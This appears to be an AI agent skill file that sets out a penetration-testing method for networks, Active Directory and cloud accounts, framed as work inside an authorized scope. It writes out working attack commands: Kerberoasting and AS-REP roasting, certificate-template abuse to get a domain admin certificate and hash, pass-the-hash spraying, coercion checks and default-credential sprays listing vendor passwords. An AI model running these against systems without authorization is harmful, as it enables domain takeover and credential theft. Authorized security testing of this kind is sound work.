---
description: >
  ネットワーク/インフラ/AD/クラウドのペネトレーションテスト方法論。
  サービス列挙、AD攻撃、クラウドセキュリティレビュー、SSL/TLS監査、
  デフォルト認証情報チェック、パッチレベル評価を含む。
---

# Infrastructure & Network Pentest Skill

This skill covers network service testing, Active Directory attack methodology, cloud security review, and infrastructure hardening assessment. All testing must remain within the authorized Rules of Engagement (RoE) scope.

---

## Trigger Conditions

Activate this skill when the user mentions any of the following:

- "infrastructure" "infra" "network pentest" "internal pentest"
- "Active Directory" "AD" "domain controller" "Kerberos"
- "cloud security" "AWS" "Azure" "GCP" "cloud review"
- "SMB" "LDAP" "SNMP" "SSH" "FTP" "DNS" "service enumeration"
- "SSL" "TLS" "certificate" "testssl"
- "default credentials" "patch level" "vulnerability assessment"
- `/infra` command execution

---

## Pre-Checks

1. Confirm target scope and RoE:
   ```
   TARGET_NETWORK="<user-specified CIDR or host list>"
   DOMAIN_NAME="<AD domain if applicable>"
   ```
2. Verify authorization documentation is available
3. Set output directory:
   ```
   PROJECT_ROOT="${BB_HUNTER_ROOT}"
   OUTPUT_DIR="$PROJECT_ROOT/workspace/engagements/$ENGAGEMENT_ID/infra"
   SCRIPTS_INFRA="$PROJECT_ROOT/scripts/infra"
   SCRIPTS_AD="$PROJECT_ROOT/scripts/ad"
   SCRIPTS_RECON_AD="$PROJECT_ROOT/scripts/recon/ad"
   SCRIPTS_RECON_CLOUD="$PROJECT_ROOT/scripts/recon/cloud"
   ```
4. Ensure tools are installed: nmap, enum4linux-ng, impacket, netexec, certipy, bloodhound-python, testssl.sh, aws-cli, az-cli, gcloud

---

## Phase 1: Network Service Discovery & Enumeration

### 1-1: Host Discovery

Identify live hosts on the target network before deep scanning. Use multiple discovery techniques to bypass host firewalls that block ICMP.

```bash
mkdir -p "$OUTPUT_DIR/discovery"

# ARP scan for local subnet (fastest, Layer 2)
nmap -sn -PR "$TARGET_NETWORK" -oA "$OUTPUT_DIR/discovery/arp_scan"

# TCP SYN ping for remote networks
nmap -sn -PS22,80,135,443,445,3389 "$TARGET_NETWORK" -oA "$OUTPUT_DIR/discovery/tcp_ping"

# Parse live hosts into a target list
grep "Status: Up" "$OUTPUT_DIR/discovery/tcp_ping.gnmap" | awk '{print $2}' | sort -u > "$OUTPUT_DIR/discovery/live_hosts.txt"

echo "[*] Live hosts: $(wc -l < "$OUTPUT_DIR/discovery/live_hosts.txt")"
```

### 1-2: Port Scanning

Run a staged scan: first a fast top-ports scan, then a full 65535-port scan on confirmed hosts. This approach balances speed with thoroughness.

```bash
mkdir -p "$OUTPUT_DIR/portscan"

# Stage 1: Fast top-1000 scan with service detection
nmap -sS -sV --top-ports 1000 -T4 --min-rate 1000 \
  -iL "$OUTPUT_DIR/discovery/live_hosts.txt" \
  -oA "$OUTPUT_DIR/portscan/top1000" \
  --open

# Stage 2: Full port scan on high-value targets
nmap -sS -p- -T4 --min-rate 2000 \
  -iL "$OUTPUT_DIR/discovery/live_hosts.txt" \
  -oA "$OUTPUT_DIR/portscan/full_port" \
  --open

# Stage 3: Targeted service/version/script scan on discovered ports
PORTS=$(grep -oP '\d+/open' "$OUTPUT_DIR/portscan/full_port.gnmap" | cut -d/ -f1 | sort -un | paste -sd,)
nmap -sS -sV -sC -p "$PORTS" \
  -iL "$OUTPUT_DIR/discovery/live_hosts.txt" \
  -oA "$OUTPUT_DIR/portscan/service_detail"
```

### 1-3: SMB Enumeration

SMB is often the most information-rich service on internal networks. Enumerate shares, users, groups, and policies. Always attempt null session first, then authenticated if credentials are available.

```bash
mkdir -p "$OUTPUT_DIR/smb"

# Null session enumeration with enum4linux-ng
enum4linux-ng -A -R "$TARGET_HOST" -oJ "$OUTPUT_DIR/smb/enum4linux_null.json"

# NetExec SMB enumeration (null session)
netexec smb "$TARGET_NETWORK" --shares -u '' -p '' | tee "$OUTPUT_DIR/smb/shares_null.txt"

# If credentials are available, enumerate with authenticated session
if [ -n "$CRED_USER" ] && [ -n "$CRED_PASS" ]; then
  netexec smb "$TARGET_NETWORK" --shares -u "$CRED_USER" -p "$CRED_PASS" \
    | tee "$OUTPUT_DIR/smb/shares_auth.txt"

  # Enumerate readable shares and spider for sensitive files
  netexec smb "$TARGET_NETWORK" -u "$CRED_USER" -p "$CRED_PASS" \
    -M spider_plus -o EXCLUDE_DIR="Windows" \
    | tee "$OUTPUT_DIR/smb/spider_results.txt"
fi
```

### 1-4: LDAP Enumeration

LDAP provides the backbone of AD information. Even without credentials, anonymous binds may reveal domain structure.

```bash
mkdir -p "$OUTPUT_DIR/ldap"

# Anonymous LDAP query for base DN
ldapsearch -x -H "ldap://$TARGET_HOST" -s base namingContexts 2>&1 \
  | tee "$OUTPUT_DIR/ldap/base_dn.txt"

# Extract base DN
BASE_DN=$(grep "namingContexts:" "$OUTPUT_DIR/ldap/base_dn.txt" | head -1 | awk '{print $2}')

# If anonymous bind works, enumerate users and groups
ldapsearch -x -H "ldap://$TARGET_HOST" -b "$BASE_DN" \
  "(objectClass=user)" sAMAccountName userPrincipalName memberOf \
  2>&1 | tee "$OUTPUT_DIR/ldap/users_anon.txt"

# Authenticated LDAP dump
if [ -n "$CRED_USER" ]; then
  ldapsearch -x -H "ldap://$TARGET_HOST" -D "$CRED_USER@$DOMAIN_NAME" -w "$CRED_PASS" \
    -b "$BASE_DN" "(objectClass=user)" \
    sAMAccountName userPrincipalName memberOf description adminCount \
    2>&1 | tee "$OUTPUT_DIR/ldap/users_auth.txt"
fi
```

### 1-5: SNMP Enumeration

SNMP v1/v2c with default community strings can reveal extensive system information including interfaces, routes, running processes, and installed software.

```bash
mkdir -p "$OUTPUT_DIR/snmp"

# Test common community strings
for community in public private manager; do
  snmpwalk -v2c -c "$community" "$TARGET_HOST" 1.3.6.1.2.1.1 2>/dev/null \
    | tee -a "$OUTPUT_DIR/snmp/snmpwalk_${community}.txt"
done

# Brute force community strings with onesixtyone
onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt \
  -i "$OUTPUT_DIR/discovery/live_hosts.txt" \
  2>&1 | tee "$OUTPUT_DIR/snmp/community_bruteforce.txt"
```

### 1-6: SSH Enumeration

```bash
mkdir -p "$OUTPUT_DIR/ssh"

# Check SSH versions and authentication methods
nmap -p22 --script ssh2-enum-algos,ssh-auth-methods \
  -iL "$OUTPUT_DIR/discovery/live_hosts.txt" \
  -oA "$OUTPUT_DIR/ssh/ssh_enum"

# Check for weak algorithms (CBC ciphers, SHA1 MACs, weak KEX)
nmap -p22 --script ssh2-enum-algos \
  -iL "$OUTPUT_DIR/discovery/live_hosts.txt" \
  -oN "$OUTPUT_DIR/ssh/ssh_algos.txt"
```

### 1-7: FTP Enumeration

```bash
mkdir -p "$OUTPUT_DIR/ftp"

# Check for anonymous FTP access
nmap -p21 --script ftp-anon \
  -iL "$OUTPUT_DIR/discovery/live_hosts.txt" \
  -oA "$OUTPUT_DIR/ftp/ftp_anon"

# Check FTP bounce and version
nmap -p21 --script ftp-bounce,ftp-syst \
  -iL "$OUTPUT_DIR/discovery/live_hosts.txt" \
  -oA "$OUTPUT_DIR/ftp/ftp_detail"
```

### 1-8: DNS Enumeration

```bash
mkdir -p "$OUTPUT_DIR/dns"

# Zone transfer attempt
dig axfr "$DOMAIN_NAME" @"$TARGET_HOST" 2>&1 | tee "$OUTPUT_DIR/dns/zone_transfer.txt"

# DNS enumeration via nmap scripts
nmap -p53 --script dns-zone-transfer,dns-cache-snoop,dns-recursion \
  --script-args "dns-zone-transfer.domain=$DOMAIN_NAME" \
  "$TARGET_HOST" -oA "$OUTPUT_DIR/dns/dns_enum"
```

---

## Phase 2: Active Directory Attack Methodology

### 2-1: BloodHound Collection

BloodHound provides a graph-based view of AD relationships. This is the single most important step in AD testing -- it reveals attack paths that manual enumeration would miss.

```bash
mkdir -p "$OUTPUT_DIR/ad/bloodhound"

# Collect all BloodHound data
bloodhound-python -c All -d "$DOMAIN_NAME" \
  -u "$CRED_USER" -p "$CRED_PASS" \
  -ns "$DC_IP" --zip \
  -o "$OUTPUT_DIR/ad/bloodhound/"

echo "[*] Import the .zip file into BloodHound GUI or CE for path analysis"
echo "[*] Key queries to run:"
echo "    - Shortest path to Domain Admins"
echo "    - Kerberoastable users with path to high-value targets"
echo "    - Users with DCSync rights"
echo "    - Computers with unconstrained delegation"
```

### 2-2: Kerberoasting

Kerberoasting targets service accounts with SPNs. Request TGS tickets and crack them offline. Focus on accounts with high privileges or weak password policies.

```bash
mkdir -p "$OUTPUT_DIR/ad/kerberoast"

# Enumerate SPNs and request TGS tickets
impacket-GetUserSPNs "$DOMAIN_NAME/$CRED_USER:$CRED_PASS" \
  -dc-ip "$DC_IP" -request \
  -outputfile "$OUTPUT_DIR/ad/kerberoast/tgs_hashes.txt"

# Crack with hashcat (mode 13100 for Kerberos 5 TGS-REP etype 23)
# hashcat -m 13100 "$OUTPUT_DIR/ad/kerberoast/tgs_hashes.txt" /path/to/wordlist.txt

echo "[*] Review which accounts have SPNs and check their privilege level in BloodHound"
echo "[*] Prioritize accounts that are members of privileged groups"
```

### 2-3: AS-REP Roasting

Target accounts with "Do not require Kerberos preauthentication" enabled. These accounts can be attacked without any credentials.

```bash
mkdir -p "$OUTPUT_DIR/ad/asrep"

# With credentials - find AS-REP roastable accounts
impacket-GetNPUsers "$DOMAIN_NAME/$CRED_USER:$CRED_PASS" \
  -dc-ip "$DC_IP" -request \
  -outputfile "$OUTPUT_DIR/ad/asrep/asrep_hashes.txt"

# Without credentials - try from a username list
impacket-GetNPUsers "$DOMAIN_NAME/" \
  -dc-ip "$DC_IP" -usersfile "$OUTPUT_DIR/ad/users.txt" \
  -request -no-pass \
  -outputfile "$OUTPUT_DIR/ad/asrep/asrep_noauth_hashes.txt"

# Crack with hashcat (mode 18200 for Kerberos 5 AS-REP etype 23)
# hashcat -m 18200 "$OUTPUT_DIR/ad/asrep/asrep_hashes.txt" /path/to/wordlist.txt
```

### 2-4: ACL Abuse

Misconfigured ACLs are among the most common AD privilege escalation paths. BloodHound identifies these, but manual verification is essential.

```bash
mkdir -p "$OUTPUT_DIR/ad/acl"

# Use dacledit to check for dangerous ACEs on high-value targets
# GenericAll, GenericWrite, WriteDACL, WriteOwner, ForceChangePassword
impacket-dacledit "$DOMAIN_NAME/$CRED_USER:$CRED_PASS" \
  -dc-ip "$DC_IP" -target "Domain Admins" -action read \
  2>&1 | tee "$OUTPUT_DIR/ad/acl/domain_admins_acl.txt"

# Check for AddMember rights
# Check for ability to modify msDS-AllowedToActOnBehalfOfOtherIdentity (RBCD)
```

**Key ACL abuse paths to check:**
- GenericAll on user: Reset password, set SPN (targeted Kerberoasting), modify msDS-AllowedToActOnBehalfOfOtherIdentity
- GenericWrite on user: Set SPN for Kerberoasting, modify logon script
- WriteDACL: Grant yourself GenericAll then escalate
- WriteOwner: Take ownership, then modify DACL
- ForceChangePassword: Reset user's password without knowing current one
- AddMember on group: Add yourself to privileged groups

### 2-5: Delegation Attacks

Delegation misconfigurations allow impersonation of privileged users. Three types: unconstrained, constrained, and resource-based constrained delegation (RBCD).

```bash
mkdir -p "$OUTPUT_DIR/ad/delegation"

# Find unconstrained delegation computers (excluding DCs)
impacket-findDelegation "$DOMAIN_NAME/$CRED_USER:$CRED_PASS" \
  -dc-ip "$DC_IP" \
  2>&1 | tee "$OUTPUT_DIR/ad/delegation/delegation_results.txt"

# For unconstrained delegation: coerce authentication + capture TGT
# For constrained delegation: use impacket-getST to request tickets
# For RBCD: if you can write msDS-AllowedToActOnBehalfOfOtherIdentity

# Constrained delegation exploitation
# impacket-getST "$DOMAIN_NAME/$SVC_USER:$SVC_PASS" \
#   -spn "cifs/$TARGET_SERVER.$DOMAIN_NAME" \
#   -impersonate Administrator \
#   -dc-ip "$DC_IP"
```

### 2-6: ADCS Exploitation (ESC1-ESC8)

Active Directory Certificate Services misconfigurations are high-impact findings. Use certipy to enumerate and exploit.

```bash
mkdir -p "$OUTPUT_DIR/ad/adcs"

# Enumerate all certificate templates and CAs
certipy find -u "$CRED_USER@$DOMAIN_NAME" -p "$CRED_PASS" \
  -dc-ip "$DC_IP" -vulnerable \
  -output "$OUTPUT_DIR/ad/adcs/certipy_enum"

echo "[*] Review certipy output for ESC1-ESC8 vulnerabilities:"
echo "    ESC1: Template allows SAN, enrollee can specify, low-priv can enroll"
echo "    ESC2: Template allows Any Purpose or no EKU"
echo "    ESC3: Template has Certificate Request Agent EKU + enrollment agent template"
echo "    ESC4: Template has vulnerable ACL (low-priv user can modify template)"
echo "    ESC5: Vulnerable ACL on CA object itself"
echo "    ESC6: CA has EDITF_ATTRIBUTESUBJECTALTNAME2 flag (any template allows SAN)"
echo "    ESC7: CA has ManageCA + ManageCertificates rights for low-priv user"
echo "    ESC8: NTLM relay to HTTP enrollment endpoint (AD CS web enrollment)"
```

**ESC1 Exploitation Example (when found):**
```bash
# Request certificate with SAN of domain admin
certipy req -u "$CRED_USER@$DOMAIN_NAME" -p "$CRED_PASS" \
  -dc-ip "$DC_IP" -ca "$CA_NAME" \
  -template "$VULN_TEMPLATE" \
  -upn "administrator@$DOMAIN_NAME" \
  -output "$OUTPUT_DIR/ad/adcs/admin_cert"

# Authenticate with the certificate to get NT hash
certipy auth -pfx "$OUTPUT_DIR/ad/adcs/admin_cert.pfx" \
  -dc-ip "$DC_IP"
```

### 2-7: Pass-the-Hash

When NTLM hashes are obtained (from SAM dump, LSASS, NTDS.dit, or Kerberoasting), use them for lateral movement without cracking.

```bash
mkdir -p "$OUTPUT_DIR/ad/pth"

# Validate hash works with NetExec
netexec smb "$TARGET_HOST" -u "$PTH_USER" -H "$NT_HASH" \
  2>&1 | tee "$OUTPUT_DIR/ad/pth/pth_validation.txt"

# Check admin access across multiple hosts
netexec smb "$TARGET_NETWORK" -u "$PTH_USER" -H "$NT_HASH" \
  --local-auth 2>&1 | tee "$OUTPUT_DIR/ad/pth/pth_spray.txt"

# Execute commands if admin access confirmed (RoE must permit)
# impacket-psexec "$DOMAIN_NAME/$PTH_USER@$TARGET_HOST" -hashes ":$NT_HASH"
```

### 2-8: Coercion Attacks

Coercion attacks force a machine account to authenticate to an attacker-controlled listener. Combined with relay or unconstrained delegation, this can achieve domain compromise.

```bash
mkdir -p "$OUTPUT_DIR/ad/coercion"

# Check for PetitPotam (MS-EFSRPC)
# Check for PrinterBug (MS-RPRN)
# Check for DFSCoerce (MS-DFSNM)

# NetExec can check for coercion vulnerabilities
netexec smb "$DC_IP" -u "$CRED_USER" -p "$CRED_PASS" \
  -M petitpotam 2>&1 | tee "$OUTPUT_DIR/ad/coercion/petitpotam_check.txt"

netexec smb "$DC_IP" -u "$CRED_USER" -p "$CRED_PASS" \
  -M printerbug 2>&1 | tee "$OUTPUT_DIR/ad/coercion/printerbug_check.txt"

echo "[*] If coercion is possible, combine with:"
echo "    - NTLM relay to ADCS HTTP endpoint (ESC8)"
echo "    - NTLM relay to LDAP (if signing not enforced) for RBCD"
echo "    - Unconstrained delegation capture"
```

---

## Phase 3: Cloud Security Review

### 3-1: AWS Security Review

Assess IAM policies, S3 bucket configurations, security groups, and common misconfigurations. Requires read-only access to the AWS account (or use enumeration tools from external perspective).

```bash
mkdir -p "$OUTPUT_DIR/cloud/aws"

# IAM enumeration
aws iam get-account-summary | tee "$OUTPUT_DIR/cloud/aws/account_summary.json"
aws iam list-users | tee "$OUTPUT_DIR/cloud/aws/users.json"
aws iam list-roles | tee "$OUTPUT_DIR/cloud/aws/roles.json"

# Find overly permissive IAM policies (look for Action: "*", Resource: "*")
aws iam list-policies --scope Local --only-attached \
  | tee "$OUTPUT_DIR/cloud/aws/attached_policies.json"

# S3 bucket audit
aws s3api list-buckets | tee "$OUTPUT_DIR/cloud/aws/buckets.json"

# Check each bucket for public access
python3 - <<'PYEOF'
import json, subprocess
with open("$OUTPUT_DIR/cloud/aws/buckets.json") as f:
    buckets = json.load(f)["Buckets"]
for b in buckets:
    name = b["Name"]
    try:
        acl = subprocess.check_output(["aws", "s3api", "get-bucket-acl", "--bucket", name])
        policy = subprocess.check_output(["aws", "s3api", "get-bucket-policy", "--bucket", name], stderr=subprocess.DEVNULL)
        pub = subprocess.check_output(["aws", "s3api", "get-public-access-block", "--bucket", name])
        print(f"[*] {name}: ACL={acl.decode()[:100]}")
    except Exception as e:
        print(f"[!] {name}: {e}")
PYEOF

# Security Group audit (look for 0.0.0.0/0 ingress rules)
aws ec2 describe-security-groups \
  --query 'SecurityGroups[?IpPermissions[?IpRanges[?CidrIp==`0.0.0.0/0`]]]' \
  | tee "$OUTPUT_DIR/cloud/aws/open_sgs.json"
```

### 3-2: Azure Security Review

```bash
mkdir -p "$OUTPUT_DIR/cloud/azure"

# RBAC assignments audit
az role assignment list --all | tee "$OUTPUT_DIR/cloud/azure/rbac_assignments.json"

# Look for overly broad role assignments (Owner/Contributor at subscription level)
az role assignment list --all \
  --query "[?roleDefinitionName=='Owner' || roleDefinitionName=='Contributor']" \
  | tee "$OUTPUT_DIR/cloud/azure/broad_roles.json"

# NSG rules audit - find rules allowing 0.0.0.0/0
az network nsg list --query '[].{Name:name, RG:resourceGroup}' \
  | tee "$OUTPUT_DIR/cloud/azure/nsgs.json"

# Storage account audit
az storage account list \
  --query '[].{Name:name, PublicAccess:allowBlobPublicAccess, HTTPSOnly:enableHttpsTrafficOnly}' \
  | tee "$OUTPUT_DIR/cloud/azure/storage_accounts.json"
```

### 3-3: GCP Security Review

```bash
mkdir -p "$OUTPUT_DIR/cloud/gcp"

# IAM policy audit
gcloud projects get-iam-policy "$GCP_PROJECT" --format=json \
  | tee "$OUTPUT_DIR/cloud/gcp/iam_policy.json"

# Look for allUsers or allAuthenticatedUsers bindings
python3 -c "
import json
with open('$OUTPUT_DIR/cloud/gcp/iam_policy.json') as f:
    policy = json.load(f)
for binding in policy.get('bindings', []):
    for member in binding.get('members', []):
        if member in ('allUsers', 'allAuthenticatedUsers'):
            print(f'[CRITICAL] {binding[\"role\"]} granted to {member}')
"

# Firewall rules audit
gcloud compute firewall-rules list --format=json \
  | tee "$OUTPUT_DIR/cloud/gcp/firewall_rules.json"

# Storage bucket audit
gsutil ls 2>/dev/null | while read bucket; do
  echo "=== $bucket ==="
  gsutil iam get "$bucket" 2>/dev/null
done | tee "$OUTPUT_DIR/cloud/gcp/bucket_iam.txt"
```

---

## Phase 4: SSL/TLS Audit

### 4-1: Comprehensive TLS Testing

TLS misconfigurations can enable interception or downgrade attacks. Test each externally facing service.

```bash
mkdir -p "$OUTPUT_DIR/tls"

# Full testssl.sh scan
testssl.sh --jsonfile "$OUTPUT_DIR/tls/testssl_results.json" \
  --htmlfile "$OUTPUT_DIR/tls/testssl_report.html" \
  --severity HIGH \
  "$TARGET_HOST:443"

# Check for specific weaknesses:
# - SSLv3/TLS 1.0/1.1 support
# - Weak cipher suites (RC4, DES, 3DES, NULL, EXPORT)
# - Missing HSTS header
# - Certificate validity and chain issues
# - BEAST, POODLE, Heartbleed, ROBOT vulnerabilities

# Multi-host scan from live hosts
while IFS= read -r host; do
  testssl.sh --quiet --jsonfile "$OUTPUT_DIR/tls/testssl_${host}.json" "$host:443" &
done < "$OUTPUT_DIR/discovery/live_hosts.txt"
wait
```

### 4-2: Certificate Analysis

```bash
# Check certificate details
echo | openssl s_client -connect "$TARGET_HOST:443" -servername "$TARGET_HOST" 2>/dev/null \
  | openssl x509 -noout -text \
  | tee "$OUTPUT_DIR/tls/cert_details.txt"

# Check for wildcard certs, expired certs, self-signed certs
# Check SAN entries for additional scope targets
echo | openssl s_client -connect "$TARGET_HOST:443" 2>/dev/null \
  | openssl x509 -noout -ext subjectAltName \
  | tee "$OUTPUT_DIR/tls/cert_san.txt"
```

---

## Phase 5: Default Credential Checking

### 5-1: Service-Specific Default Credential Checks

Default credentials are a common finding in internal assessments. Test systematically across all discovered services.

```bash
mkdir -p "$OUTPUT_DIR/default_creds"

# NetExec default credential spray against SMB
netexec smb "$TARGET_NETWORK" -u "administrator" -p "admin Password1 P@ssw0rd" \
  --no-bruteforce 2>&1 | tee "$OUTPUT_DIR/default_creds/smb_defaults.txt"

# SSH default credentials
netexec ssh "$TARGET_NETWORK" -u "root admin" -p "root admin toor password" \
  --no-bruteforce 2>&1 | tee "$OUTPUT_DIR/default_creds/ssh_defaults.txt"

# Web management interfaces (check nmap output for web services)
# Common targets: Tomcat (/manager), Jenkins, phpMyAdmin, Grafana, Kibana
echo "[*] Check the following web interfaces for default credentials:"
echo "    Tomcat: tomcat/tomcat, admin/admin, tomcat/s3cret"
echo "    Jenkins: admin/admin (or no auth required)"
echo "    Grafana: admin/admin"
echo "    Kibana: elastic/changeme"
echo "    phpMyAdmin: root/(empty)"
echo "    IPMI: ADMIN/ADMIN, admin/admin"
echo "    iDRAC: root/calvin"
echo "    ILO: Administrator/(serial number)"
echo "    ESXi: root/(empty or set during install)"

# SNMP default community strings (already covered in Phase 1-5)
# IPMI hash dump (if IPMI on port 623 is found)
nmap -p623 --script ipmi-cipher-zero,ipmi-version \
  -iL "$OUTPUT_DIR/discovery/live_hosts.txt" \
  -oA "$OUTPUT_DIR/default_creds/ipmi_check"
```

---

## Phase 6: Patch Level Assessment

### 6-1: OS and Service Version Analysis

Compare discovered service versions against known vulnerability databases to identify missing patches.

```bash
mkdir -p "$OUTPUT_DIR/patch_assessment"

# Parse nmap service versions and check for known CVEs
python3 - <<'PYEOF'
import xml.etree.ElementTree as ET
import json

tree = ET.parse("$OUTPUT_DIR/portscan/service_detail.xml")
root = tree.getroot()

findings = []
for host in root.findall('host'):
    ip = host.find('address').get('addr')
    for port in host.findall('.//port'):
        portid = port.get('portid')
        service = port.find('service')
        if service is not None:
            svc_name = service.get('name', 'unknown')
            svc_product = service.get('product', '')
            svc_version = service.get('version', '')
            findings.append({
                "ip": ip,
                "port": portid,
                "service": svc_name,
                "product": svc_product,
                "version": svc_version
            })

with open("$OUTPUT_DIR/patch_assessment/service_versions.json", "w") as f:
    json.dump(findings, f, indent=2)

print(f"[*] Parsed {len(findings)} service entries for patch assessment")
PYEOF

# Use nmap vulnerability scripts for targeted CVE checks
nmap --script vuln -p "$PORTS" \
  -iL "$OUTPUT_DIR/discovery/live_hosts.txt" \
  -oA "$OUTPUT_DIR/patch_assessment/vuln_scan"
```

### 6-2: Windows Patch Level (if authenticated)

```bash
# NetExec to check Windows build numbers
netexec smb "$TARGET_NETWORK" -u "$CRED_USER" -p "$CRED_PASS" \
  2>&1 | tee "$OUTPUT_DIR/patch_assessment/windows_versions.txt"

# Check for critical missing patches via SMB
# EternalBlue (MS17-010)
nmap --script smb-vuln-ms17-010 -p445 \
  -iL "$OUTPUT_DIR/discovery/live_hosts.txt" \
  -oA "$OUTPUT_DIR/patch_assessment/ms17_010"

# ZeroLogon (CVE-2020-1472)
netexec smb "$DC_IP" -u '' -p '' -M zerologon \
  2>&1 | tee "$OUTPUT_DIR/patch_assessment/zerologon.txt"

# PrintNightmare (CVE-2021-34527)
netexec smb "$TARGET_NETWORK" -u "$CRED_USER" -p "$CRED_PASS" \
  -M printnightmare 2>&1 | tee "$OUTPUT_DIR/patch_assessment/printnightmare.txt"

# noPac / sAMAccountName spoofing (CVE-2021-42278 + CVE-2021-42287)
netexec smb "$DC_IP" -u "$CRED_USER" -p "$CRED_PASS" \
  -M nopac 2>&1 | tee "$OUTPUT_DIR/patch_assessment/nopac.txt"
```

---

## Error Recovery

| Error | Resolution |
|-------|-----------|
| Tool not installed | Check PATH, install via apt/pip/go, or skip phase with note |
| Authentication failure | Verify credentials, check account lockout policy first |
| Network unreachable | Verify VPN/tunnel, check routing, confirm scope |
| Permission denied | Confirm RoE permits the action, check sudo requirements |
| Timeout on large networks | Reduce scan scope, increase parallelism carefully |
| Rate limiting / IDS alerts | Reduce scan speed, use -T2 for nmap, add delays |

---

## Completion Checklist

- [ ] Host discovery completed, live host list generated
- [ ] Full port scan completed on all live hosts
- [ ] Service enumeration completed (SMB, LDAP, SNMP, SSH, FTP, DNS)
- [ ] BloodHound collection completed and paths analyzed
- [ ] Kerberoasting and AS-REP roasting attempted
- [ ] ACL abuse paths identified and documented
- [ ] Delegation misconfigurations checked
- [ ] ADCS enumeration completed (ESC1-ESC8)
- [ ] Cloud security review completed (if in scope)
- [ ] SSL/TLS audit completed on all HTTPS services
- [ ] Default credentials tested across all services
- [ ] Patch level assessment completed with CVE correlation
- [ ] All findings documented with evidence in `$OUTPUT_DIR/`

---

## Post-Completion Reporting

Summarize the following for the engagement lead:

- Total live hosts discovered vs. expected
- Critical/high findings count by category
- AD attack paths identified (shortest path to DA)
- Cloud misconfigurations with business impact
- Missing patches with known exploits
- Default credentials found
- Recommended remediation priority order
